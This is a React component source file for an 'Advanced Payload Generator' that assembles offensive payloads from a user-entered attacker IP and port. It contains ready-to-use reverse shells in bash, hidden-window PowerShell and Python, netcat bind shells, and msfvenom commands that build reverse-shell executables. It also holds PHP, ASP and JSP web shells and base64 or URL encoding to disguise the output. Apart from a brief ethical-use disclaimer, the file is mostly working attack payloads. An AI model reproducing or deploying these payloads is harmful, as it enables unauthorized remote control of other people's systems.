import { useState } from "react";
import { Card, CardContent } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Input } from "@/components/ui/input";

const PayloadGenerator = () => {
  const [payloadType, setPayloadType] = useState("reverse-shell");
  const [platform, setPlatform] = useState("linux");
  const [lhost, setLhost] = useState("");
  const [lport, setLport] = useState("4444");
  const [payload, setPayload] = useState("");
  const [encoding, setEncoding] = useState("none");

  const generatePayload = () => {
    let generatedPayload = "";

    switch (payloadType) {
      case "reverse-shell":
        if (platform === "linux") {
          generatedPayload = `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`;
        } else if (platform === "windows") {
          generatedPayload = `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${lhost}",${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
        } else if (platform === "python") {
          generatedPayload = `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'`;
        }
        break;
      
      case "bind-shell":
        if (platform === "linux") {
          generatedPayload = `nc -lvp ${lport} -e /bin/bash`;
        } else if (platform === "windows") {
          generatedPayload = `nc.exe -lvp ${lport} -e cmd.exe`;
        }
        break;

      case "msfvenom":
        if (platform === "linux") {
          generatedPayload = `msfvenom -p linux/x64/shell_reverse_tcp LHOST=${lhost} LPORT=${lport} -f elf > shell.elf`;
        } else if (platform === "windows") {
          generatedPayload = `msfvenom -p windows/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f exe > shell.exe`;
        }
        break;

      case "web-shell":
        if (platform === "php") {
          generatedPayload = `<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; }?>`;
        } else if (platform === "asp") {
          generatedPayload = `<%eval request("cmd")%>`;
        } else if (platform === "jsp") {
          generatedPayload = `<%@ page import="java.util.*,java.io.*"%><%if (request.getParameter("cmd") != null) {out.println("Command: " + request.getParameter("cmd") + "<BR>");Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));OutputStream os = p.getOutputStream();InputStream in = p.getInputStream();DataInputStream dis = new DataInputStream(in);String disr = dis.readLine();while ( disr != null ) {out.println(disr);disr = dis.readLine();}}%>`;
        }
        break;
    }

    // Apply encoding
    if (encoding === "base64" && generatedPayload) {
      generatedPayload = btoa(generatedPayload);
    } else if (encoding === "url" && generatedPayload) {
      generatedPayload = encodeURIComponent(generatedPayload);
    }

    setPayload(generatedPayload);
  };

  const copyToClipboard = () => {
    navigator.clipboard.writeText(payload);
  };

  const getPayloadTypeOptions = () => {
    switch (payloadType) {
      case "web-shell":
        return ["php", "asp", "jsp"];
      default:
        return ["linux", "windows", "python", "php"];
    }
  };

  return (
    <Card className="bg-cyber-light/50 backdrop-blur-sm border-slate-700 col-span-2">
      <CardContent className="p-6">
        <div className="flex items-center mb-4">
          <div className="w-10 h-10 bg-red-500/20 rounded-lg flex items-center justify-center mr-3">
            <i className="fas fa-bomb text-red-400"></i>
          </div>
          <h3 className="text-xl font-semibold">Advanced Payload Generator</h3>
        </div>
        
        <p className="text-slate-400 mb-4">
          Generate custom payloads for penetration testing and red team operations.
        </p>
        
        <div className="space-y-4">
          <div className="grid grid-cols-2 gap-4">
            <Select value={payloadType} onValueChange={setPayloadType}>
              <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
                <SelectValue placeholder="Payload Type" />
              </SelectTrigger>
              <SelectContent className="bg-cyber-darker border-slate-600">
                <SelectItem value="reverse-shell">Reverse Shell</SelectItem>
                <SelectItem value="bind-shell">Bind Shell</SelectItem>
                <SelectItem value="msfvenom">MSFVenom</SelectItem>
                <SelectItem value="web-shell">Web Shell</SelectItem>
              </SelectContent>
            </Select>

            <Select value={platform} onValueChange={setPlatform}>
              <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
                <SelectValue placeholder="Platform" />
              </SelectTrigger>
              <SelectContent className="bg-cyber-darker border-slate-600">
                {getPayloadTypeOptions().map(option => (
                  <SelectItem key={option} value={option}>
                    {option.toUpperCase()}
                  </SelectItem>
                ))}
              </SelectContent>
            </Select>
          </div>

          {payloadType !== "web-shell" && (
            <div className="grid grid-cols-2 gap-4">
              <Input
                placeholder="LHOST (Your IP)"
                value={lhost}
                onChange={(e) => setLhost(e.target.value)}
                className="bg-cyber-darker border-slate-600 focus:border-matrix-green"
              />
              <Input
                placeholder="LPORT (Your Port)"
                value={lport}
                onChange={(e) => setLport(e.target.value)}
                className="bg-cyber-darker border-slate-600 focus:border-matrix-green"
              />
            </div>
          )}

          <Select value={encoding} onValueChange={setEncoding}>
            <SelectTrigger className="bg-cyber-darker border-slate-600 focus:border-matrix-green">
              <SelectValue />
            </SelectTrigger>
            <SelectContent className="bg-cyber-darker border-slate-600">
              <SelectItem value="none">No Encoding</SelectItem>
              <SelectItem value="base64">Base64</SelectItem>
              <SelectItem value="url">URL Encoding</SelectItem>
            </SelectContent>
          </Select>
          
          <Button 
            onClick={generatePayload}
            className="w-full bg-matrix-green text-cyber-dark hover:bg-neon-cyan"
          >
            Generate Payload
          </Button>
          
          <div className="bg-cyber-darker border border-slate-600 rounded-lg p-4 min-h-32 relative">
            {payload ? (
              <div className="relative">
                <pre className="text-xs font-mono text-red-400 whitespace-pre-wrap break-all pr-8">
                  {payload}
                </pre>
                <Button
                  onClick={copyToClipboard}
                  className="absolute top-0 right-0 h-6 px-2 text-xs bg-slate-600 hover:bg-slate-500"
                >
                  <i className="fas fa-copy"></i>
                </Button>
              </div>
            ) : (
              <div className="text-xs text-slate-500 font-mono text-center py-8">
                Configure payload parameters and click "Generate Payload"
              </div>
            )}
          </div>

          <div className="bg-yellow-500/10 border border-yellow-500/30 rounded-lg p-3">
            <div className="flex items-center text-yellow-400 text-sm">
              <i className="fas fa-exclamation-triangle mr-2"></i>
              <span className="font-semibold">Ethical Use Only</span>
            </div>
            <p className="text-yellow-300 text-xs mt-1">
              These payloads are for authorized penetration testing and educational purposes only. 
              Unauthorized use is illegal and unethical.
            </p>
          </div>
        </div>
      </CardContent>
    </Card>
  );
};

export default PayloadGenerator;